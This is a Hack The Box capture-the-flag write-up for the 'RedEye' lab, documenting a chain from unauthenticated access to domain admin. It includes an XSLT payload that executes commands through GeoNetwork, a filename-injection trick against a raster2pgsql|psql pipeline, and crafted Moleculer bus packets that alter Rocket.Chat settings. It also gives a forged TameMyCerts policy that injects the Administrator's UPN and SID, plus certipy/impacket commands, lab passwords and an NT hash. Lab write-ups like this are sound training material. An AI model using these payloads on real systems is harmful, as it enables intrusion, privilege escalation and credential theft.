# Hack The Box: RedEye

## Overview

**Target:** `10.129.228.216` (GN01; a first instance at `10.129.228.56` was reset halfway through)  
**Domain:** `airways.htb` — DC01 `192.168.100.1`, WKSTN01 `192.168.100.3`, GN01 `192.168.100.2`  
**Starting point:** nothing (unauthenticated)

RedEye is a Debian 13 host that runs GeoNetwork 4.4.11 and Rocket.Chat 8.8 next to a small raster-ingest pipeline, and it is the only door into `192.168.100.0/24`. The chain has three "password" problems and a certificate authority that trusts its clients too much:

1. Unauthenticated formatter upload in GeoNetwork → XSLT with Java extension calls → command execution as `geonetwork`.
2. Filename injection into `raster2pgsql … | psql` in the raster-ingest unit → command execution as `gisops` → `gabby.t` in `/etc/airport-gis/notify.env`, valid on the domain too.
3. SSH forwarding with that account (nologin shell, but keys still authenticate) → SOCKS and port forwards into the internal network.
4. Rocket.Chat's unauthenticated Moleculer TCP bus → arbitrary settings → admin account → a direct message holding `isabel.o`'s password, flagged "change at next logon".
5. `isabel.o` cannot log on until the password is changed; Kerberos kpasswd is a dead end on this DC, SAMR is not.
6. `isabel.o` is a local administrator on WKSTN01 (user flag).
7. `isabel.o` also has an RDP session on DC01, from which `C:\PolicyFiles\User.xml` (TameMyCerts policy) is written.
8. A `User` certificate for `isabel.o` comes back naming `Administrator` with SID `-500` → PKINIT → Administrator NT hash (root flag).

## Flags

- **User:** `5311ce7c5317827c44be22cd0cbecb5b`
- **Root:** `2f3e824c002afab1dbad9c92990906a7`

## 1. Enumeration

A full TCP scan shows four ports:

```text
22/tcp    ssh
80/tcp    http      nginx
443/tcp   https     nginx
3000/tcp  Rocket.Chat
```

nginx routes by `Host` header. `geo.airways.htb` serves GeoNetwork 4.4.11 under `/geonetwork`, `chat.airways.htb` serves Rocket.Chat 8.8 on port 3000 and `sts.airways.htb` is the AD FS endpoint for the domain (one relying party: Rocket.Chat). GeoNetwork's own Jetty listener only exists on `127.0.0.1:8080`.

Public record IDs come from `/geonetwork/srv/api/sitemap`; `GET /geonetwork/srv/api/info` hands every anonymous client the cookies used below.

A fresh instance takes about four minutes after boot before nginx stops answering with its "Starting up…" placeholder page (HTTP 502) and forwards to GeoNetwork.

## 2. GeoNetwork: unauthenticated formatter upload

GeoNetwork lets an administrator install "formatters", XSLT bundles that render a metadata record. The upload endpoint is `FormatterAdminApi.addFormatter`:

```java
@RequestMapping(
    method = RequestMethod.POST,
    value = "/{portal}/api/formatters",
    produces = {MediaType.APPLICATION_JSON_VALUE})
@ResponseBody
@ResponseStatus(value = HttpStatus.CREATED)
public void addFormatter(@RequestParam("file") MultipartFile[] file) throws Exception {
```

Every other method in that class carries `@PreAuthorize("hasAuthority('UserAdmin')")`. This one does not, so the only gate is Spring Security's CSRF filter, which is satisfied by echoing the anonymous `XSRF-TOKEN` cookie in an `X-XSRF-TOKEN` header.

Two request details are not obvious and cost a lot of time:

- The handler declares `produces = application/json`. Without `Accept: application/json` Spring does not select the mapping, the request falls through to the legacy Jeeves dispatcher and the answer is a misleading `ServiceNotFoundEx: Service not found`.
- The request needs `Host: geo.airways.htb`, otherwise nginx does not route to GeoNetwork.

A formatter is a zip with a `view.xsl` at its root. Rendering it, `GET /geonetwork/srv/api/records/<uuid>/formatters/<name>?…`, compiles that stylesheet with Saxon-B 9.1.0.8 (XSLT 2.0) and passes the request parameters as stylesheet parameters. Saxon-B still allows reflexive Java extension functions, `xsl:result-document` with `file:` URIs and `unparsed-text()`, which is everything needed for command execution as the `geonetwork` user:

```xml
<xsl:stylesheet version="2.0"
  xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
  xmlns:rt="java:java.lang.Runtime"
  xmlns:pr="java:java.lang.Process"
  exclude-result-prefixes="rt pr">
  <xsl:output method="text"/>
  <!-- c = shell script body, f = unique id used for the temp file names -->
  <xsl:param name="c"/>
  <xsl:param name="f">0</xsl:param>
  <xsl:template match="/">
    <xsl:result-document href="file:///tmp/{concat('run-', $f, '.sh')}" method="text">
      <xsl:value-of select="concat('exec &gt; /var/lib/geonetwork/data/resources/htmlcache/', $f, '.txt 2&gt;&amp;1')"/>
      <xsl:text>&#10;</xsl:text>
      <xsl:value-of select="$c"/>
    </xsl:result-document>
    <xsl:variable name="p" select="rt:exec(rt:getRuntime(), concat('/bin/sh /tmp/run-', $f, '.sh'))"/>
    <xsl:value-of select="pr:waitFor($p)"/>
    <xsl:value-of select="unparsed-text(concat('file:///var/lib/geonetwork/data/resources/htmlcache/', $f, '.txt'))"/>
  </xsl:template>
</xsl:stylesheet>
```

The script is written to a file first because `Runtime.exec` takes a single string; `pr:waitFor` blocks until it finishes and returns its exit code, and `unparsed-text` returns the captured output. The response is therefore `<exit code><output>` in a single request.

```bash
$ python3 gn.py 'id; hostname'
uid=999(geonetwork) gid=989(geonetwork) groups=989(geonetwork)
GN01
```

GN01 listens on more services than it exposes: PostgreSQL and MongoDB on loopback, GeoNetwork on `127.0.0.1:8080`, Rocket.Chat on `:3000` and, on all interfaces, `*:41785` (section 6).

## 3. `geonetwork` → `gisops`: raster-ingest filename injection

A systemd path unit watches a spool directory that `geonetwork` can write to:

```text
PathExistsGlob=/srv/gis/spool/incoming/*.tif      → aodb-ingest.service
User=gisops, PrivateNetwork=yes, ExecStart=/usr/local/bin/aodb-ingest.sh
drwxrws--- geonetwork gisops /srv/gis/spool/incoming
```

The ingest script loads each raster into PostgreSQL:

```bash
layer=$(basename "${src%.*}")
if raster2pgsql -s 4326 -d -I -C -F -t 256x256 "$src" "gis.${layer}" \
     | psql -q -d "geonetwork_db" -U "gis_etl"; then
```

`raster2pgsql` puts the table name inside double quotes but never escapes a quote that is already in it. A file named `z"; \! id; # .tif` turns the first statement into:

```sql
DROP TABLE IF EXISTS "gis.z"; \! id; # .tif" CASCADE;
```

`psql` reads that from standard input and executes `\!` as a client-side meta-command. The client process is the ingest service, so the command runs as `gisops`.

Five constraints had to be solved one at a time:

1. **No `/` in a file name.** The injected command rebuilds the separator at runtime from the first character of the working directory: `d=$(pwd|cut -c1)`.
2. **It must be a real raster.** `raster2pgsql` prints nothing for anything else, so the injection never reaches `psql`. `mk_tiff.py` builds a valid 1×1 8-bit GeoTIFF (231 bytes).
3. **Lowercase only.** `raster2pgsql` lower-cases the table name, so `$PATH` and `$PWD` come out empty; only lower-case variable names and `pwd` survive.
4. **It runs five times.** The table name appears on five lines of the `raster2pgsql` stream; a `.done` marker makes only the first run do the work.
5. **No shared `/tmp`, no network.** `geonetwork.service` has `PrivateTmp=yes`, and the ingest unit has `PrivateNetwork=yes`. The hand-off goes through `/dev/shm/gx`, a directory owned by `geonetwork` (the parent is sticky), and results come back as files.

As `gisops`, the group-readable credential file for the chat notifier is in reach:

```text
$ cat /etc/airport-gis/notify.env          # -rw-r----- root gisops
RC_URL=https://chat.airways.htb
RC_CHANNEL=ops-aim
RC_ONCALL_GROUP=aim-oncall
RC_USER=gabby.t
RC_PASS=behKRZudaZ0!
```

The comment above it says a real service account was never approved, so a person's account is used instead. `gabby.t / behKRZudaZ0!` binds to the domain over LDAPS. Both are baked into the image, so this step is not needed again after a reset.

## 4. Tunnel into `192.168.100.0/24`

GN01 resolves and reaches the domain (DC01 `.1`, WKSTN01 `.3`). `geonetwork` has `/usr/sbin/nologin`, so there is no shell, but public-key authentication and connection forwarding still work. A key added to `/opt/geonetwork/.ssh/authorized_keys` gives a tunnel in a reconnect loop:

```bash
ssh -i keys/redeye_gn01 -N geonetwork@10.129.228.216 \
  -D 127.0.0.1:1080 \
  -L 127.0.0.1:1636:192.168.100.1:636  -L 127.0.0.1:1389:192.168.100.1:389 \
  -L 127.0.0.1:13389:192.168.100.1:3389 -L 127.0.0.1:13390:192.168.100.3:3389
```

`pivot.py` replaces `socket.socket` with a SOCKS socket (`pysocks`), so impacket, `ldap3` and certipy all use the tunnel without further changes. Internal names do not resolve on the attacking host, so every client takes an IP plus the NetBIOS/DNS name separately (`SMBConnection(remoteHost=ip, remoteName=name)`), and impacket's default timeouts are too short for the VPN: pass 30–40 seconds.

## 5. `airways.htb` as `gabby.t`

`ad.py` enumerates the domain over LDAPS (`ldap3`, paged searches, `check_names=False` for the DNS and certificate classes). What matters for later:

| Fact | Value |
|---|---|
| DC01 | Windows Server 2022 Datacenter, CA `AIRWAYS-DC01-CA` (ADCS), RDP, WinRM |
| WKSTN01 | Windows 10, RDP; GPO sets `LmCompatibilityLevel=2` |
| `isabel.o` | `GP Management`, `Platform Engineers`, `BUILTIN\Remote Desktop Users`; `pwdLastSet=0` |
| password policy | complexity on, length 7, history 24, **no lockout** |
| domain SID | `S-1-5-21-829808936-2739584302-670142182` |

`nTSecurityDescriptor` comes back empty for `gabby.t` on every object, so ACLs cannot be read; no-op write probes against users, groups, GPOs and the CA were all `INSUFF_ACCESS_RIGHTS`. The domain policy requires LDAP signing and enforces channel binding (`LDAPServerIntegrity=2`, `LdapEnforceChannelBinding=2` in the Preferences `Registry.xml`), which rules out relaying NTLM into LDAP.

## 6. Rocket.Chat: the unauthenticated Moleculer bus

Rocket.Chat 8.8 builds its service broker with the Moleculer TCP transporter (`moleculer` 0.14.35). On this instance the transporter is `Transporters.TCP` listening on `*:41785`, without any authentication. The listener is on GN01 itself, not only on loopback, but the port is not forwarded by nginx; it is reached through the tunnel.

The wire format is the TCP parser from `moleculer/src/transporters/tcp/parser.js`:

```text
byte 0      XOR of bytes 1..5
bytes 1..4  big-endian total length (header + payload)
byte 5      packet type (1 = EVENT)
payload     JSON, protocol version "4"
```

The first idea, an `EVENT` named `watch.settings` for `MeteorService`, is delivered but does nothing here: the deployment uses the in-process `LocalBroker`, and events from the TCP transporter are only dispatched to services that subscribed through the transporter. What is reachable is the `matrix` service, whose `broadcast` event handler is registered for the network and forwards into `StreamerCentral.instances[streamName]`. The server-only `local` stream forwards its `broadcast` events to `api.broadcastLocal`, and that reaches `MeteorService`'s handler, which calls `settings.set(setting)`. So one packet emulates a second Rocket.Chat instance relaying a setting change:

```python
def local_setting(_id, value, client_action="updated"):
    return event("broadcast", {
        "streamName": "local", "eventName": "broadcast",
        "args": [{"eventName": "watch.settings",
                  "args": [{"clientAction": client_action,
                            "setting": {"_id": _id, "value": value}}]}]})
```

With arbitrary settings, account registration was switched on and new accounts were given the `admin` role (`Accounts_RegistrationForm`, `Accounts_Registration_AuthenticationServices_Enabled`, `Accounts_Registration_Users_Default_Roles`; all three were set back to `Disabled` / `true` / `user` afterwards). The `busprobe1` account created this way is an administrator of the chat.

Administrators see public channels and user lists, but reading a direct message requires being in the room. `users.update` accepts a new password for any user, so `owen.f` got a temporary chat password and the `owen.f` ↔ `isabel.o` conversation could be read with `im.history`:

```text
owen.f:  reset the password to ChangeTempP4ss123! ... It's set to change-at-next-logon
```

The same conversation also documents an outgoing webhook (`LEGACY-1487`) to `http://192.168.100.3:47132/`, a Python `http.server` on WKSTN01 that only ever replied `200`; it was not needed.

The password and the DM are part of the image, so on a fresh instance this whole section can be skipped.

## 7. `isabel.o`: a correct password that cannot log on

`ChangeTempP4ss123!` is right, but nothing accepts it:

```text
LDAPS simple bind            invalidCredentials
SMB (NTLM) on DC01/WKSTN01   0xc0000224 STATUS_PASSWORD_MUST_CHANGE
Kerberos AS                  KDC_ERR_KEY_EXPIRED (e-data carries the same 0xc0000224)
```

`pwdLastSet` is `0`, the "user must change password at next logon" state. NTLM and LDAP simple binds perform a logon, which is refused in that state.

### Kerberos kpasswd: a dead end on this DC

The textbook answer is RFC 3244 (kpasswd, port 464). It almost works:

- The lab's clocks run **seven hours ahead** of real time, so the first `AS-REQ` is answered with `KRB_AP_ERR_SKEW`. Every `KRB-ERROR` carries the server time in `stime`, so `kpasswd.py` learns the skew from one request for a random non-existent principal and installs a stand-in for the `datetime` module inside impacket that shifts every generated timestamp. No account is touched.
- A plain TGT request is refused with `KDC_ERR_KEY_EXPIRED` for every KDC option bit. What the KDC does answer is an `AS-REQ` that names `kadmin/changepw` as the service: it returns the ticket for the password service directly (RC4 session key, valid for two minutes).
- The password service itself never talks back. On TCP 464 the listener completes the handshake, waits when given only a length prefix, and closes on unparsable content, but a correctly framed `AP-REQ` + `KRB-PRIV` (with or without the 2-byte lengths, key usage 7 or 11, with or without a subkey, with or without mutual authentication) gets no reply. On UDP 464 nothing is answered at all; that was verified from GN01 itself, with a valid `AS-REQ` on UDP 88 as the control.

### SAMR: the way that works

`SamrUnicodeChangePasswordUser2` authenticates with the old password instead of a logon, so it works while NTLM is refused. It is what Samba's `net rpc password` does, and it is callable over a NULL SMB session:

```python
smb = SMBConnection(remoteName="DC01.airways.htb", remoteHost="192.168.100.1")
smb.login("", "")
dce = transport.SMBTransport("DC01.airways.htb", filename="samr", smb_connection=smb).get_dce_rpc()
dce.connect()
dce.bind(samr.MSRPC_UUID_SAMR)
samr.hSamrUnicodeChangePasswordUser2(dce, "\x00", "Isabel.O", oldpw, newpw)
```

The first attempt came back with `STATUS_PASSWORD_RESTRICTION`: the new password contained "Isabel", and the complexity check rejects passwords that contain part of the account's full name. With `RedEye.Nova#2026x` the return value is `0`, and an LDAPS bind as `AIRWAYS\Isabel.O` succeeds.

## 8. WKSTN01: user flag

`isabel.o` (SID `…-1638`) is a direct member of `BUILTIN\Administrators` on WKSTN01, so the administrative share is readable:

```text
\\WKSTN01\C$\Users\Administrator\Desktop\user.txt
5311ce7c5317827c44be22cd0cbecb5b
```

## 9. DC01: the TameMyCerts policy file

`isabel.o` is in `BUILTIN\Remote Desktop Users` and has an RDP session on DC01. It is not an administrative session: the terminal server ignores client-supplied shells (`/shell:…` in FreeRDP) and always starts `cmd.exe` running `sconfig`, the "Welcome to Windows Server 2022 Datacenter" menu. A stock headless client can neither see nor click that, and this Mac has no Accessibility permission for synthetic keystrokes, so the session was driven by hand:

```bash
sdl-freerdp /v:127.0.0.1:13389 '/u:AIRWAYS\Isabel.O' '/p:RedEye.Nova#2026x' \
  /cert:ignore /drive:x,$PWD/rdp_share /gdi:sw /w:1024 /h:768 \
  -clipboard -printer -smartcard -audio -microphone -wallpaper -aero
```

In the session: `15` (Exit to command line → PowerShell), then:

```powershell
copy \\tsclient\x\User.xml C:\PolicyFiles\User.xml
```

`rdp_share/loop.ps1` was then started from the same drive to get a command channel (`rdpjob.py` drops `run.cmd` and reads `out.txt`), which confirmed the file: `C:\PolicyFiles\User.xml`, 944 bytes, next to the immutable `GroupPolicy_Audit.xml`.

### ADCS: the certificate that claims to be the Administrator

ADCS is Microsoft's PKI: a certificate authority issues certificates based on templates, and the template defines who can enroll, the EKU and what goes into the certificate. PKINIT allows a certificate to be used for Kerberos logon, and the SID extension can carry the user's security identifier.

The `AIRWAYS-DC01-CA` CA uses TameMyCerts.Policy, a third-party policy module that rewrites the SAN and adds custom extensions from an XML file per template. `PolicyDirectory` is `C:\PolicyFiles`, the scheme is `<TemplateName>.xml`, and the file is reloaded on every request, with no service restart.

The ACL is the problem: `BUILTIN\Users` has `(CI)(AD)` and `(CI)(WD)`, which means it can create new files. Existing ones, such as `GroupPolicy_Audit.xml`, are immutable, which gives the false impression that the directory is protected. The `User` template can be requested by Domain Users and carries the client-authentication EKU.

`User.xml` has two parts. The first clears the SAN the requester already sends: rules with `Value=""` and `Force=true` remove isabel's UPN and `rfc822Name`, and the next rule injects the Administrator UPN. The second adds the SID extension (`1.3.6.1.4.1.311.25.2`) with the DER for SID `-500`:

```xml
<CertificateRequestPolicy>
  <OutboundSubjectAlternativeName>
    <OutboundSubjectRule>
      <Field>userPrincipalName</Field>
      <Value></Value>
      <Mandatory>false</Mandatory>
      <Force>true</Force>
    </OutboundSubjectRule>
    <OutboundSubjectRule>
      <Field>rfc822Name</Field>
      <Value></Value>
      <Mandatory>false</Mandatory>
      <Force>true</Force>
    </OutboundSubjectRule>
    <OutboundSubjectRule>
      <Field>userPrincipalName</Field>
      <Value>Administrator@airways.htb</Value>
      <Mandatory>true</Mandatory>
      <Force>true</Force>
    </OutboundSubjectRule>
  </OutboundSubjectAlternativeName>
  <CustomCertificateExtensions>
    <CustomCertificateExtension>
      <Oid>1.3.6.1.4.1.311.25.2</Oid>
      <Value>MD2gOwYKKwYBBAGCNxkCAaAtBCtTLTEtNS0yMS04Mjk4MDg5MzYtMjczOTU4NDMwMi02NzAxNDIxODItNTAw</Value>
    </CustomCertificateExtension>
  </CustomCertificateExtensions>
</CertificateRequestPolicy>
```

The blob is `SEQUENCE { [0] { OID 1.3.6.1.4.1.311.25.2, [0] { OCTET STRING "S-1-5-21-829808936-2739584302-670142182-500" } } }`, built from the `objectSid` read over LDAP. The base64 printed in the reference writeup decodes to `…-2739544302-…`, which is not this domain's SID; it was rebuilt rather than copied.

## 10. Certificate, PKINIT and root flag

The request is a normal enrollment as `isabel.o` for the `User` template (MS-ICPR over `\pipe\cert`). `certk.py` is a thin wrapper around certipy that routes sockets through the tunnel and applies the same clock shim:

```bash
.venv/bin/python certk.py req -u Isabel.O@airways.htb -p 'RedEye.Nova#2026x' \
  -dc-ip 192.168.100.1 -target 192.168.100.1 -ca AIRWAYS-DC01-CA \
  -template User -key-size 2048 -timeout 40 -out adm
```

```text
[*] Successfully requested certificate
[*] Request ID is 15
[*] Got certificate with UPN 'Administrator@airways.htb'
[*] Certificate object SID is 'S-1-5-21-829808936-2739584302-670142182-500'
```

The certificate belongs to isabel, but it says it is the Administrator. PKINIT believes the SID:

```bash
.venv/bin/python certk.py auth -pfx adm.pfx -username Administrator \
  -domain airways.htb -dc-ip 192.168.100.1
```

```text
[*] Using principal: administrator@airways.htb
[*] Got TGT
[*] Saved credential cache to 'administrator.ccache'
[*] Got hash for 'administrator@airways.htb':
    aad3b435b51404eeaad3b435b51404ee:c15cb8f78e8d2be4b3abefb3808844c2
```

The rest is pass-the-hash:

```text
\\DC01\C$\Users\Administrator\Desktop\root.txt
2f3e824c002afab1dbad9c92990906a7
```

Domain Users to Domain Admin, with no CA restart and no interaction on the DC's side.

## 11. What did not work

| Idea | Why it failed |
|---|---|
| ACL abuse as `gabby.t` | security descriptors unreadable, every no-op write denied |
| NTLM relay into LDAP/LDAPS | signing required and channel binding enforced |
| ADIDNS wildcard record (the reference writeup's path) | the `airwayhtb` zone does not exist in this instance |
| AD FS | the only relying party is Rocket.Chat |
| Outgoing webhook listener on WKSTN01:47132 | a plain `http.server` that answers `200` to everything |
| Kerberos kpasswd (RFC 3244) | the password service on 464 never answers, on either transport |
| Automated RDP (alternate shell, redirected drive) | the terminal server always starts `sconfig` |

## 12. State left on the lab

Cleanup was deliberately skipped on the final instance.

- `isabel.o`'s domain password is now `RedEye.Nova#2026x` (was `ChangeTempP4ss123!`, flagged change-at-next-logon).
- `C:\PolicyFiles\User.xml` is most likely still present on DC01. The removal command was cancelled; the machine went offline before that could be confirmed.
- Certificate request 15 (`User` template, names Administrator) is issued and not revoked. `adm.pfx` and `administrator.ccache` are in the working directory.
- An RDP session for `isabel.o` may still exist on DC01 (open or disconnected); `loop.ps1` was running in it.
- GN01: SSH key in `/opt/geonetwork/.ssh/authorized_keys`, formatter `rce1`, `/tmp/udpbridge.py` (TCP→UDP relay, still running as `geonetwork`) and `/tmp/udpprobe.py`.
- On the first instance, which no longer exists: Rocket.Chat admin `busprobe1`, a new chat password (`Owen.Chat.Reset#2026x`) for `owen.f`, and an outgoing webhook.

## Remediation

- **GeoNetwork:** require an administrative authority on `POST …/api/formatters`, and compile untrusted XSLT with extension functions disabled.
- **Ingest pipeline:** never build SQL identifiers or command lines from file names; pass the table name as a `psql` variable and reject names outside `[a-z0-9_]`.
- **Service credentials:** do not keep a person's domain password in a config file for a bot; use a real service account.
- **Moleculer bus:** do not listen on all interfaces without authentication.
- **Password hygiene:** temporary passwords handed out in chat, accounts parked in "must change" state, and a person's account in local Administrators on a workstation turn one chat compromise into domain control.
- **TameMyCerts:** restrict `C:\PolicyFiles` to Administrators and SYSTEM, and never let a policy hand the requester a foreign UPN or SID.
- **KDC:** a certificate whose SID extension names another account should not yield that account's TGT.

The CA policy directory is the codification of a simple idea: if the module reads a file whose name the attacker chooses, and the directory accepts new files, the attacker controls the policy. There is no need to write to the service or restart anything.
